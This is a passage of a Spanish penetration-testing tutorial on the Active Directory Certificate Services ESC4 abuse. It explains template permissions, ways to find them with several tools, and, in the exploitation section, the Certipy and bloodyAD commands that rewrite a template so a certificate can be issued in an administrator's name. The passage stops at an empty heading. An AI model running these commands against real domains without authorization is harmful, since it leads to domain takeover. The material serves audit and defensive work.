---
title: "ADCS ESC4: permisos de escritura sobre plantillas de certificado"
date: 2026-12-02T11:15:00+01:00
description: "ESC4 en ADCS: en qué consiste, cómo se identifica en un dominio, cómo se explota desde Linux y desde Windows, cómo se detecta y un caso de uso completo."
tags: ["Active Directory", "ADCS", "ESC4", "Kerberos", "PKINIT", "certipy", "bloodyAD", "BloodHound"]
toc: true
draft: false
---

**ESC4** es uno de los abusos conocidos del servicio de certificados de Active Directory (ADCS), y permite que una cuenta con algún permiso de escritura sobre una plantilla de certificado termine con un certificado a nombre de cualquier otra cuenta del dominio (un administrador, por ejemplo). Para conseguirlo, la cuenta modifica la plantilla hasta que acepta que quien pide el certificado elija a nombre de quién se emite, lo pide con el nombre de la víctima e inicia sesión con él. Para reproducirlo hace falta una cuenta del dominio que tenga ese permiso sobre una plantilla publicada y poder llegar por red al controlador de dominio y a la autoridad de certificación (que a veces son la misma máquina).

## Background

ESC4 es el nombre que recibe, en el catálogo de abusos de ADCS, el control indebido sobre una plantilla de certificado, es decir, que una cuenta sin privilegios pueda modificar el objeto que la define. Forma parte de las ocho técnicas originales, de ESC1 a ESC8, que Will Schroeder y Lee Christensen, de [SpecterOps](https://specterops.io/), publicaron en junio de 2021 en [Certified Pre-Owned](https://specterops.io/research/certified-pre-owned/), donde figura como [*Vulnerable Certificate Template Access Control*](https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/esc4-vulnerable-certificate-template-access-control).

### Plantillas y permisos de control

Una **plantilla de certificado** es un objeto de Active Directory, de clase `pKICertificateTemplate`, [almacenado en el contenedor](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) `CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration` del bosque. Sus atributos contienen la configuración que la CA aplica al emitir un certificado de ese tipo, desde los usos que admite hasta el origen del nombre del titular. Como cualquier objeto del directorio, tiene un **descriptor de seguridad** con un propietario y una lista de control de acceso (DACL). En esa lista, el permiso de **inscripción**, o *Enroll*, determina qué cuentas pueden solicitar certificados de la plantilla, y los de **control del objeto**, qué cuentas pueden cambiar su contenido. Estos últimos [son cinco](https://docs.specterops.io/ghostpack-docs/Certify.wik-mdx/esc4-vulnerable-certificate-template-access-control), la propiedad del objeto (*Owner*), el control total (*Full Control*), la escritura de sus atributos (*Write Property*), el cambio de propietario (*Write Owner*) y la modificación de la DACL (*Write Dacl*).

Con cualquiera de los cinco se acaba pudiendo modificar la plantilla, aunque con unos se escribe directamente y con otros hay que dar antes algún paso.

| Permiso | Qué concede | Camino hasta modificar la plantilla |
|---|---|---|
| Propiedad del objeto (`Owner`) | El propietario puede modificar la DACL aunque no figure en ella | Concederse el control total y modificar |
| Control total (`Full Control`, que BloodHound llama `GenericAll`) | Escribir cualquier atributo, la DACL y el propietario | Modificar directamente |
| Escritura de atributos (`Write Property`, o `GenericWrite`) | Escribir los atributos de configuración | Modificar directamente (la DACL queda fuera de su alcance) |
| Cambio de propietario (`Write Owner`) | Hacerse propietario del objeto | Hacerse propietario, concederse el control total y modificar |
| Modificación de la DACL (`Write Dacl`) | Añadir y quitar entradas de la DACL | Concederse el control total y modificar |

![Caminos desde cada permiso de control hasta la modificación de la plantilla](esc4-permisos.svg)

En la consola de plantillas (`certtmpl.msc`) estos permisos se conceden desde la pestaña de seguridad con dos casillas, "Full Control" y ["Write"](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc725621%28v=ws.10%29), y la segunda entrega de una vez la escritura de atributos, la modificación de la DACL y el cambio de propietario. Por eso es habitual encontrar los tres juntos, en manos del grupo al que alguien marcó esa casilla sin pensar en todo lo que incluye. El otro origen frecuente es el propietario, porque quien crea una plantilla duplicando otra queda como propietario del objeto, y si lo hizo con una cuenta personal esa cuenta conserva el control aunque nadie se lo haya delegado.

### Funcionamiento del abuso

Por defecto solo los grupos administrativos, como `Domain Admins` y `Enterprise Admins`, tienen permisos de control sobre las plantillas. ESC4 aparece cuando una delegación concede alguno de ellos a una cuenta o a un grupo sin privilegios. La cuenta que controla la plantilla puede reescribir su configuración hasta dejarla en las condiciones de otra técnica del catálogo, y la más directa es [**ESC1**](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation), que permite solicitar un certificado a nombre de cualquier cuenta del dominio. Exige cuatro condiciones en la plantilla, que acepte que el solicitante indique el titular del certificado, que incluya un uso de clave extendido (EKU) válido para autenticarse, como `Client Authentication`, que se emita sin aprobación de un responsable ni firmas autorizadas, y que conceda el derecho de inscripción a la cuenta que hace la solicitud. Con control sobre el objeto, **cada una de esas condiciones es un atributo o una entrada de la DACL que se puede escribir**.

Por ejemplo, una organización puede tener una plantilla para el inicio de sesión con tarjeta inteligente en la que solo se inscriben los administradores, y delegar su mantenimiento en el equipo que gestiona la PKI con un permiso de control total. Tal como está, la plantilla es segura, porque construye el titular del certificado a partir de la cuenta que lo solicita y solo los administradores pueden pedirlo. Pero cualquier miembro de ese equipo puede activar la opción de indicar el titular en la solicitud, concederse el derecho de inscripción y pedir un certificado a nombre de un administrador del dominio. **El fallo de configuración lo introduce la propia cuenta que tiene permiso para escribir en la plantilla**.

Es lo mismo que le pasa a un usuario de Linux que está fuera de `sudoers` pero puede escribir en ese fichero (o en alguno de `/etc/sudoers.d/`): tal como está el sistema no puede ejecutar nada como root, pero le basta con añadirse una línea para poder hacerlo todo, y con borrarla después para que nadie note la diferencia.

![Cadena de ESC4: la cuenta escribe en la plantilla, pide un certificado a nombre de otra cuenta y se autentica con él como esa cuenta](esc4-cadena.svg)

Paso a paso, la cuenta empieza por **escribir en la plantilla** lo que le falta (lo habitual es activar el indicador que deja elegir el titular y concederse la inscripción), y a continuación **solicita a la CA un certificado** indicando como titular la cuenta que quiere suplantar. La CA, que aplica la configuración que la plantilla tiene en ese momento en el directorio, acepta ese titular y emite el certificado. Con él, la cuenta **se autentica ante el KDC mediante PKINIT** y recibe un TGT de la cuenta suplantada, con todos sus grupos y privilegios. Al terminar toca **devolver la plantilla a su estado original**, que en una auditoría va siempre incluido.

![Flujo de ESC4: modificación de la plantilla en el directorio, solicitud del certificado a la CA, autenticación por PKINIT ante el KDC y restauración de la plantilla](esc4-flujo.svg)

Con el mismo control la plantilla se puede llevar también a otras configuraciones (si le añadimos una política de emisión vinculada a un grupo, por ejemplo, queda en las condiciones que contamos en [ADCS ESC13](https://ciberguenzas.github.io/posts/adcs-esc13/)), pero dejar que el solicitante elija el titular es el camino más corto y el que da acceso a cualquier cuenta.

### Atributos implicados

En el directorio, esas cuatro condiciones se corresponden con atributos de la plantilla (la de la aprobación y las firmas ocupa dos), y son justo los atributos que después vamos a leer para valorar la plantilla y a escribir para modificarla.

| Condición | Atributo | Valor que la cumple |
|---|---|---|
| El solicitante indica el titular | [`msPKI-Certificate-Name-Flag`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-crtd/1192823c-d839-4bc3-9b6b-fa8c53507ae1) | Indicador `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` (`0x00000001`) activo |
| Sin aprobación de un responsable | [`msPKI-Enrollment-Flag`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-crtd/ec71fd43-61c2-407b-83c9-b52272dec8a1) | Indicador `CT_FLAG_PEND_ALL_REQUESTS` (`0x00000002`) inactivo |
| Sin firmas autorizadas | `msPKI-RA-Signature` | `0` |
| EKU válido para autenticarse | `pKIExtendedKeyUsage` y `msPKI-Certificate-Application-Policy` | `Client Authentication` (`1.3.6.1.5.5.7.3.2`), `PKINIT Client Authentication` (`1.3.6.1.5.2.3.4`), `Smart Card Logon` (`1.3.6.1.4.1.311.20.2.2`), `Any Purpose` (`2.5.29.37.0`) o ningún EKU |
| Permiso de inscripción | `nTSecurityDescriptor` | Una entrada con el derecho extendido `Enroll` (`0e10c968-78fb-11d2-90d4-00c04f79dc55`) o con el control total |

## Condiciones necesarias

Las cuatro condiciones anteriores las podemos escribir nosotros, así que lo que de verdad tiene que darse en un dominio para que ESC4 funcione es otra cosa, y tiene que darse **todo a la vez**.

| Condición | Por qué hace falta | Dónde se comprueba |
|---|---|---|
| La cuenta tiene un **permiso de control** sobre la plantilla, directo o a través de un grupo | Es lo que permite reescribirla | Propietario y DACL de la plantilla |
| La plantilla está **publicada en una CA** | La CA solo emite certificados de las plantillas que tiene publicadas, y publicar una exige permisos sobre la propia CA | Lista de plantillas de la CA |
| Una cuenta que controlemos tiene **permiso de inscripción en esa CA** | La CA exige su propio permiso, además del de la plantilla | Permisos de la CA |
| La CA es **de confianza para la autenticación** en el dominio | Sin ello el KDC rechaza el certificado | Objeto `NTAuthCertificates` del bosque |

Las dos últimas casi siempre se dan por supuestas, porque de serie cualquier usuario autenticado puede inscribirse en una CA de empresa y la CA queda registrada como de confianza al instalarla. La que de verdad limita la técnica es la segunda, ya que con el control de una plantilla que ninguna CA publica se puede escribir en ella todo lo que se quiera sin que nadie llegue a emitir un certificado.

En cambio, **la plantilla no tiene que ser vulnerable de antemano en ningún otro sentido**. Da igual que exija aprobación, que le falte un EKU de autenticación o que solo los administradores puedan inscribirse, porque todo eso son atributos que el permiso de control deja reescribir. La excepción son los permisos de escritura limitados a un atributo concreto (el de `msPKI-Certificate-Name-Flag`, por ejemplo), con los que el abuso solo es posible si el resto de la configuración ya encaja.

En cuanto al alcance, el certificado se puede pedir a nombre de **cualquier cuenta**, de usuario o de equipo y de cualquier dominio del bosque (las plantillas y la CA son comunes a todos), de modo que en la práctica ESC4 sobre una plantilla publicada equivale al compromiso del dominio. Por eso BloodHound dibuja esta relación hasta el nodo del dominio.

## Herramientas

Todo se puede hacer con Certipy y `bloodyAD` desde Linux o con Certify y Rubeus desde Windows, que son las que siguen mantenidas a día de hoy. Las guías más antiguas hacen estos mismos cambios con PowerView, StandIn o modifyCertTemplate, que llevan años sin actualizarse, y por eso aquí se quedan fuera.

| Herramienta | Plataforma | Uso en este artículo |
|---|---|---|
| [Certipy](https://github.com/ly4k/Certipy) | Linux | Enumerar ADCS, modificar y restaurar la plantilla, solicitar el certificado y autenticarse con él |
| [bloodyAD](https://github.com/CravateRouge/bloodyAD) | Linux | Consultar los permisos efectivos y escribir atributos, propietario y DACL por LDAP |
| [Impacket](https://github.com/fortra/impacket) | Linux | Solicitar tickets de Kerberos y utilizar el ticket obtenido |
| [BloodHound](https://bloodhound.specterops.io/) | Cualquiera | Representar en un grafo el camino entre la cuenta y el dominio |
| [RustHound-CE](https://github.com/g0h4n/RustHound-CE) | Linux | Recoger los datos del dominio para BloodHound, incluidos los de ADCS |
| [SharpHound](https://bloodhound.specterops.io/collect-data/ce-collection/sharphound-flags) | Windows | Recoger los datos del dominio para BloodHound, incluidos los de ADCS |
| [Certify](https://github.com/GhostPack/Certify) | Windows | Enumerar ADCS, modificar la plantilla y solicitar el certificado |
| [Rubeus](https://github.com/GhostPack/Rubeus) | Windows | Solicitar el TGT con el certificado |
| [Locksmith](https://github.com/jakehildreth/Locksmith) | Windows | Auditar las plantillas de todo el dominio |
| PowerShell (módulo de Active Directory y ADSI) | Windows | Leer y modificar la plantilla sin herramientas externas |

{{< nota >}}
**NOTA**: El subcomando `template` de Certipy cambió de opciones en la versión 5 (lo que en la 4.X era `-save-old` y `-configuration` ahora es `-write-default-configuration`, `-write-configuration` y `-save-configuration`), así que muchas guías publicadas ya no sirven tal cual. Los comandos de este artículo son los de la versión 5. En Kali el paquete de Certipy instala el comando `certipy-ad` (fuera de Kali se llama `certipy`) y el de bloodyAD instala `bloodyad`, en minúsculas (`bloodyAD` es el nombre que queda al instalarlo con `pipx`). RustHound-CE no está en los repositorios de Kali y se instala con `cargo install rusthound-ce`.
{{< /nota >}}

### Dominios con NTLM deshabilitado

Casi todos los comandos admiten dos formas de autenticación, con usuario y contraseña o con un ticket de Kerberos, y la segunda es la única que funciona cuando el dominio tiene **NTLM deshabilitado**. En ese caso lo primero es pedir el TGT de la cuenta con `impacket-getTGT`, que lo guarda en `[USUARIO].ccache` (en el directorio de trabajo), y a partir de ahí las herramientas lo leen de la variable de entorno `KRB5CCNAME` cuando se lanzan con su opción de Kerberos, que casi siempre es `-k`.

```bash
impacket-getTGT [DOMINIO]/[USUARIO]:[PASSWORD]
```

## Identificación

Sabiendo qué condiciones tienen que cumplirse, identificar ESC4 es responder a una pregunta, **quién puede escribir en cada plantilla publicada**, y la ventaja es que la respuesta está en el directorio y cualquier cuenta autenticada puede leerla (el descriptor de seguridad de las plantillas es legible de serie). Lo que cambia de una herramienta a otra es desde qué punto de vista responde: unas dicen lo que puede hacer la cuenta con la que se lanzan y otras listan lo que puede hacer cada cuenta del dominio.

| Herramienta | Cómo señala ESC4 |
|---|---|
| Certipy | Bloque `Object Control Permissions` de la plantilla, campo `User ACL Principals` y línea `ESC4` en `[!] Vulnerabilities` |
| bloodyAD | Líneas `permission: WRITE`, `OWNER: WRITE` y `DACL: WRITE` bajo el nombre distinguido de la plantilla |
| BloodHound | Relación `ADCSESC4` entre la cuenta y el dominio, y relaciones de control hacia el nodo de la plantilla |
| Certify | Bloque `Object Control Permissions` y una línea `ESC4` |
| PowerShell | Propietario y entradas de la DACL en `nTSecurityDescriptor` |

### Enumeración con Certipy

El punto de partida es el mismo `certipy-ad find` que usamos en [ADCS ESC13](https://ciberguenzas.github.io/posts/adcs-esc13/), que recorre las CA y las plantillas del dominio y, con `-vulnerable` y `-stdout`, se queda con las que tienen alguna debilidad y las muestra por pantalla. Le pasamos el usuario y la contraseña (`-u` y `-p`) y la dirección del DC (`-dc-ip`).

```bash
certipy-ad find -u [USUARIO]@[DOMINIO] -p [PASSWORD] -dc-ip [IP_DC] -vulnerable -stdout
```

Con un ticket de Kerberos, `-k` sustituye al usuario y la contraseña, y `-target` y `-dc-host` indican el DC por su nombre (en `find` las dos opciones apuntan al DC, porque las consultas van contra el directorio).

```bash
KRB5CCNAME=[USUARIO].ccache certipy-ad find -k -target [FQDN_DC] -dc-host [FQDN_DC] -dc-ip [IP_DC] -vulnerable -stdout
```

Cuando la cuenta tiene control sobre una plantilla, el bloque de esa plantilla termina con la línea `ESC4 : User has dangerous permissions.` (o `Template is owned by user.` si es su propietaria), y encima de ella el campo **`User ACL Principals`** dice a través de qué cuenta o de qué grupo le llega ese control. El detalle está un poco más arriba, en `Object Control Permissions`, que reparte los permisos en un campo por cada tipo.

| Permiso | Campo de `certipy` |
|---|---|
| Propiedad del objeto | `Owner` |
| Control total | `Full Control Principals` |
| Cambio de propietario | `Write Owner Principals` |
| Modificación de la DACL | `Write Dacl Principals` |
| Escritura de atributos | `Write Property` seguido del derecho extendido que esa cuenta tiene además (`Write Property Enroll`, por ejemplo) |

Esa marca tiene truco, porque **Certipy evalúa ESC4 para la cuenta con la que lo lanzamos**: si el permiso lo tiene otra (la del equipo de soporte, por ejemplo, y nosotros hemos entrado con la de un usuario cualquiera), `-vulnerable` deja la plantilla fuera aunque la delegación exista. Para revisar el dominio entero hay que lanzar `find` sin `-vulnerable` y leer el bloque `Object Control Permissions` de cada plantilla publicada, buscando cualquier nombre que no sea un grupo de administración.

Y ni siquiera así está todo, porque ese bloque tiene un punto ciego (comprobado en el código de las versiones 5.0.4 y 5.1.0, y [reportado](https://github.com/ly4k/Certipy/issues/353) también por otros usuarios): el control total sale siempre, pero los permisos de escritura de una cuenta o de un grupo solo se listan cuando además tiene algún derecho extendido sobre la plantilla, como el de inscripción. Un grupo al que se le dio la escritura con la casilla "Write" pero que no puede inscribirse **tiene la plantilla en sus manos y no aparece en la salida**. Tampoco aparecen las escrituras limitadas a un atributo concreto, y las entradas de denegación no se tienen en cuenta. Por eso merece la pena contrastar siempre con alguna de las herramientas que siguen.

### Permisos efectivos con bloodyAD

La forma más fiable de saber qué puede escribir la cuenta con la que estamos es preguntárselo al propio DC, y eso es lo que hace `bloodyAD` con `get writable`, que lista los objetos del directorio sobre los que la cuenta autenticada tiene algún permiso de escritura. La respuesta la calcula el controlador de dominio para esa cuenta (con todos sus grupos, incluidos los anidados y los de otros dominios, y con las denegaciones ya aplicadas), y por eso recoge permisos que las herramientas que interpretan la DACL por su cuenta pueden pasar por alto. Hace falta la versión 2.5.1 o una posterior, que es la que incluye en la búsqueda la partición de configuración (donde están las plantillas), porque las anteriores se limitan a la del dominio.

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] get writable
```

Con un ticket de Kerberos, `-k` sustituye a `-u` y `-p`, igual que en el resto de comandos de `bloodyAD` del artículo. Una plantilla sobre la que la cuenta tiene control aparece con su nombre distinguido seguido de hasta tres líneas, que se corresponden con tres de los permisos del Background: `permission: WRITE` indica que puede escribir atributos, `OWNER: WRITE` que puede cambiar el propietario y `DACL: WRITE` que puede modificar la DACL. Cuando la lista es larga, `--otype pKICertificateTemplate` la reduce a las plantillas y `--detail` enumera los atributos concretos que se pueden escribir, que es lo que permite distinguir una escritura completa de una limitada a unos pocos atributos.

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] get writable --otype pKICertificateTemplate --detail
```

### Enumeración con BloodHound

Certipy y `bloodyAD` responden por la cuenta con la que se lanzan, y **BloodHound** es el que responde por todas a la vez, porque calcula la relación [`ADCSESC4`](https://bloodhound.specterops.io/resources/edges/adcs-esc4) para cada cuenta del dominio que cumple las condiciones. Antes hay que recoger los datos con un colector que incluya los objetos de ADCS, y aquí vale lo que contamos en [ADCS ESC13](https://ciberguenzas.github.io/posts/adcs-esc13/): `bloodhound-ce-python` no los recoge, así que desde Linux usamos `rusthound-ce` (el dominio en `-d`, la cuenta en `-u` y `-p`, la dirección del DC en `-i` y `--zip` para empaquetar el resultado).

```bash
rusthound-ce -d [DOMINIO] -u [USUARIO]@[DOMINIO] -p [PASSWORD] -i [IP_DC] --zip
```

Con un ticket de Kerberos, `-k` sustituye a la cuenta y la contraseña, `-f` indica el nombre completo del DC y `--ldaps` hace la conexión sobre LDAPS.

```bash
KRB5CCNAME=[USUARIO].ccache rusthound-ce -d [DOMINIO] -k -f [FQDN_DC] --zip --ldaps
```

Desde un equipo Windows del dominio el colector es SharpHound, cuya recogida completa (`-c All`) incluye el método `CertServices`.

```powershell
SharpHound.exe -c All
```

Una vez importado el zip, la relación `ADCSESC4` sale de la cuenta (o de uno de sus grupos) y llega al **nodo del dominio**, y BloodHound solo la dibuja cuando además se cumplen las condiciones de la CA: que la plantilla esté publicada, que la cuenta pueda inscribirse en esa CA y que la CA sea de confianza para la autenticación. Para ver los permisos que hay detrás, las relaciones de control llegan al nodo de la plantilla (de tipo `CertTemplate`) con el nombre del permiso: `Owns`, `GenericAll`, `GenericWrite`, `WriteOwner` y `WriteDacl`, más `WritePKINameFlag` y `WritePKIEnrollmentFlag` para las escrituras limitadas a esos dos atributos. En la pestaña "Cypher", esta consulta devuelve todas las relaciones `ADCSESC4` del dominio.

```text
MATCH p=()-[:ADCSESC4]->(:Domain) RETURN p
```

Y esta otra, todos los permisos de control sobre plantillas, cumplan o no el resto de condiciones. En ella aparecerán también los grupos de administración, que tienen esos permisos de serie, y lo que hay que buscar es cualquier otro origen.

```text
MATCH p=()-[:Owns|GenericAll|GenericWrite|WriteOwner|WriteDacl|WritePKINameFlag|WritePKIEnrollmentFlag]->(:CertTemplate) RETURN p
```

### Enumeración con Certify

Desde un equipo Windows, el papel de Certipy lo hace **Certify**, cuyo subcomando `enum-templates` se queda con las plantillas habilitadas y vulnerables (`--filter-enabled` y `--filter-vulnerable`) y oculta las entradas de los administradores (`--hide-admins`) para que el resultado sea más fácil de leer.

```powershell
Certify.exe enum-templates --filter-enabled --filter-vulnerable --hide-admins
```

La plantilla afectada aparece con la línea `ESC4 : The template has insecure delegated permissions.` y con un bloque `Object Control Permissions` que lista quién tiene cada permiso (`Owner`, `Full Control`, `Write Owner`, `Write Dacl` y `Write Property`). Por defecto Certify clasifica las vulnerabilidades desde el punto de vista de los grupos integrados de pocos privilegios (`Everyone`, `Authenticated Users`, `Domain Users`, `Domain Computers` y `Users`), de modo que una delegación hecha a una cuenta o a un grupo concretos queda fuera del filtro. Para esos casos están `--current-user` y `--target-user`, que evalúan las plantillas con los grupos de la cuenta que ejecuta el comando o de la que indiquemos.

```powershell
Certify.exe enum-templates --filter-enabled --filter-vulnerable --hide-admins --target-user [USUARIO]
```

Esa sintaxis es la de Certify 2, y con la versión 1 los permisos de las plantillas se consultan con `Certify.exe find /showAllPermissions`.

### Enumeración con PowerShell

Cuando no podemos llevar herramientas al equipo, el descriptor de seguridad se lee a mano con `Get-ADObject` (del módulo de Active Directory de PowerShell). Lo más cómodo es guardar antes la ruta del contenedor de plantillas en una variable.

```powershell
$ConfigNC = (Get-ADRootDSE).configurationNamingContext
$TemplateContainer = "CN=Certificate Templates,CN=Public Key Services,CN=Services,$ConfigNC"
```

Del descriptor de la plantilla nos interesan el propietario y la lista de entradas.

```powershell
$sd = (Get-ADObject "CN=[PLANTILLA],$TemplateContainer" -Properties nTSecurityDescriptor).nTSecurityDescriptor
$sd.Owner
$sd.Access
```

En la lista, cada entrada tiene la cuenta o el grupo en `IdentityReference` y el permiso en `ActiveDirectoryRights`, y las que conceden control son las de tipo `Allow` cuyo permiso incluye `GenericAll`, `WriteOwner`, `WriteDacl`, `GenericWrite` o `WriteProperty`. En las de `WriteProperty` hay que mirar además el campo `ObjectType`, que a ceros significa todos los atributos y con cualquier otro valor limita la escritura al atributo (o al conjunto de atributos) que identifica ese GUID. Esa comprobación importa, porque una escritura limitada a un atributo ajeno a las condiciones (`msPKI-OID-User-Notice`, por ejemplo) no sirve para nada.

Para auditar un dominio completo sin recorrer las plantillas una a una está [Locksmith](https://github.com/jakehildreth/Locksmith), un módulo de PowerShell que audita ADCS entero y que admite `ESC4` entre los análisis de su parámetro `-Scans` (necesita un equipo unido al dominio con los módulos `ActiveDirectory` y `ServerManager`).

```powershell
Install-Module -Name Locksmith -Scope CurrentUser
Invoke-Locksmith -Scans ESC4
```

### Enumeración por LDAP desde Linux

La misma lectura se puede hacer desde Linux con `bloodyAD`, cuyo subcomando `get object` devuelve los atributos de un objeto, y que con `--resolve-sd` traduce el descriptor de seguridad a una lista legible de cuentas y permisos. En los comandos que siguen, `[DN_PLANTILLA]` es el nombre distinguido de la plantilla, `CN=[PLANTILLA],CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,[DN_BOSQUE]`.

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] get object '[DN_PLANTILLA]' --attr nTSecurityDescriptor --resolve-sd
```

### Valoración de la plantilla

Con el permiso localizado, antes de escribir nada toca mirar **cuánto le falta a la plantilla** para cumplir las cuatro condiciones del Background, porque de eso depende qué atributos vamos a tocar. La configuración completa la da el mismo `certipy-ad find`, esta vez sin `-vulnerable` y recortado con `grep` a las líneas de la plantilla.

```bash
certipy-ad find -u [USUARIO]@[DOMINIO] -p [PASSWORD] -dc-ip [IP_DC] -stdout | grep -A 45 'Template Name.*[PLANTILLA]'
```

Cada condición tiene su campo en ese bloque, de modo que se pueden repasar una a una, y las que ya se cumplen son atributos que dejaremos sin tocar.

| Condición | Campo de `certipy` | Valor que la cumple |
|---|---|---|
| Plantilla publicada y habilitada | `Certificate Authorities` y `Enabled` | El nombre de una CA y `True` |
| El solicitante indica el titular | `Enrollee Supplies Subject` | `True` |
| EKU válido para autenticarse | `Client Authentication` | `True` |
| Sin aprobación ni firmas | `Requires Manager Approval` y `Authorized Signatures Required` | `False` y `0` |
| Permiso de inscripción | `Enrollment Rights` | Una cuenta que controlemos o uno de sus grupos |

De ese bloque interesan además `Validity Period`, que es el tiempo durante el que valdrá el certificado que obtengamos, y `Certificate Name Flag`, cuyo valor actual hay que anotar porque es uno de los que vamos a sobrescribir.

## Explotación desde Linux

A partir de aquí el trabajo es el que adelantaba el Background: **modificar la plantilla**, **pedir el certificado a nombre de otra cuenta**, **iniciar sesión con él** y **dejar la plantilla como estaba**. Para lo primero hay dos caminos, el automático de Certipy, que sobrescribe la plantilla entera, y el manual, que cambia solo los atributos que hacen falta.

### Copia de la configuración original

Antes de escribir guardamos la configuración de la plantilla, que es lo que después nos permitirá dejarla como estaba. El subcomando `template` de Certipy la vuelca en un fichero JSON con `-save-configuration` (añade la extensión `.json` al nombre que le demos), y se autentica igual que `find`. En `-template` va el nombre de la plantilla tal como lo muestra `Template Name`, respetando mayúsculas y minúsculas.

```bash
certipy-ad template -u [USUARIO]@[DOMINIO] -p [PASSWORD] -dc-ip [IP_DC] -template [PLANTILLA] -save-configuration [PLANTILLA]-original
```

Si vamos a modificarla a mano con `bloodyAD`, la copia son los valores actuales de los atributos que pensamos tocar.

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] get object '[DN_PLANTILLA]' --attr msPKI-Certificate-Name-Flag,msPKI-Enrollment-Flag,msPKI-RA-Signature,pKIExtendedKeyUsage,msPKI-Certificate-Application-Policy
```

### Modificación con Certipy

El camino automático es la opción `-write-default-configuration` del subcomando `template`, que sustituye la configuración de la plantilla por una que ya las cumple todas.

```bash
certipy-ad template -u [USUARIO]@[DOMINIO] -p [PASSWORD] -dc-ip [IP_DC] -template [PLANTILLA] -write-default-configuration
```

Con un ticket de Kerberos, las opciones son las mismas que en `find`.

```bash
KRB5CCNAME=[USUARIO].ccache certipy-ad template -k -target [FQDN_DC] -dc-host [FQDN_DC] -dc-ip [IP_DC] -template [PLANTILLA] -write-default-configuration
```

Antes de escribir, Certipy guarda la configuración actual en `[PLANTILLA].json`, muestra la lista de cambios y pide confirmación (`-force` la omite). Lo que escribe es prácticamente una plantilla nueva encima de la que había: deja `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` como único indicador del nombre y `Client Authentication` como único EKU, quita la aprobación y las firmas, fija la validez en un año y **sustituye la DACL completa** por una que da el control total (y con él la inscripción) a `Authenticated Users`.

Es comodísimo, pero mientras la plantilla esté así **cualquier cuenta del dominio puede hacer lo mismo que nosotros**, y además deja de servir a sus usuarios legítimos, que se quedan sin sus EKU y sin sus permisos de inscripción hasta que la restauremos. Desde la versión 5.1.0 se puede acotar un poco, porque la opción admite un SID (`-write-default-configuration [SID_USUARIO]`) que recibe el control en lugar de `Authenticated Users`, a los que solo deja la lectura (con un aviso de la propia herramienta: si el SID es de una cuenta que no controlamos, perdemos la posibilidad de restaurar). Y hay un caso en el que directamente falla, porque todos los cambios viajan en una única escritura que incluye la DACL: con un permiso que solo alcanza a los atributos, el DC la rechaza entera y hay que ir por el camino manual.

{{< nota >}}
**NOTA**: Certipy guarda la copia en `[PLANTILLA].json` cada vez que escribe. En una segunda ejecución el fichero ya existe y Certipy pregunta si lo sobrescribe, y responder `y` sustituye la copia buena por la configuración ya modificada. Conviene duplicar el fichero en cuanto se crea, o haber hecho antes la copia con `-save-configuration` y otro nombre.
{{< /nota >}}

### Modificación atributo por atributo

El camino manual toca **solo los atributos que le faltan a la plantilla**, y es el adecuado cuando el permiso es parcial o cuando no queremos dejarla inservible ni abierta a todo el dominio. Cada condición pendiente es una escritura con `bloodyAD set object`, que recibe el nombre distinguido del objeto, el atributo y el valor nuevo en `-v` (el valor sustituye al que hubiera, y la opción se repite cuando el atributo admite varios).

![La misma plantilla antes y después de la modificación, con el atributo que cambia en cada campo](esc4-plantilla.svg)

Para que el solicitante pueda indicar el titular escribimos `1` en `msPKI-Certificate-Name-Flag`, lo que deja `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` como único indicador activo.

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] set object '[DN_PLANTILLA]' msPKI-Certificate-Name-Flag -v 1
```

Si la plantilla exige aprobación, el indicador `CT_FLAG_PEND_ALL_REQUESTS` se desactiva escribiendo en `msPKI-Enrollment-Flag` el valor actual menos `2` (con un valor original de `43`, por ejemplo, se escribe `41`), y las firmas autorizadas se quitan con un `0` en `msPKI-RA-Signature`.

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] set object '[DN_PLANTILLA]' msPKI-Enrollment-Flag -v [VALOR_SIN_APROBACION]
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] set object '[DN_PLANTILLA]' msPKI-RA-Signature -v 0
```

Cuando le falta un EKU de autenticación, el OID de `Client Authentication` se escribe en los dos atributos que guardan los usos del certificado (en las plantillas de la versión 2 o posterior la CA aplica `msPKI-Certificate-Application-Policy` y en las de la versión 1, `pKIExtendedKeyUsage`, así que con los dos se cubren ambos casos).

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] set object '[DN_PLANTILLA]' pKIExtendedKeyUsage -v 1.3.6.1.5.5.7.3.2
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] set object '[DN_PLANTILLA]' msPKI-Certificate-Application-Policy -v 1.3.6.1.5.5.7.3.2
```

Queda el permiso de inscripción, que vive en la DACL y por tanto exige poder modificarla (con la propiedad del objeto, el control total o `Write Dacl`). `add genericAll` concede el control total sobre el objeto a la cuenta que indiquemos, por su nombre o por su SID, y ese control incluye la inscripción (es más de lo que hace falta, y por eso es lo primero que se retira al terminar).

```bash
bloodyAD --host [FQDN_DC] -d [DOMINIO] -u [USUARIO] -p [PASSWORD] add genericAll '[DN_PLANTILLA]' [USUARIO]
```

La cuenta que recibe el permiso puede ser distinta de la que escribe, y eso resulta útil cuando una cuenta controla la plantilla y es otra la que va a pedir el certificado.

### Permisos sobre el propietario y la DACL

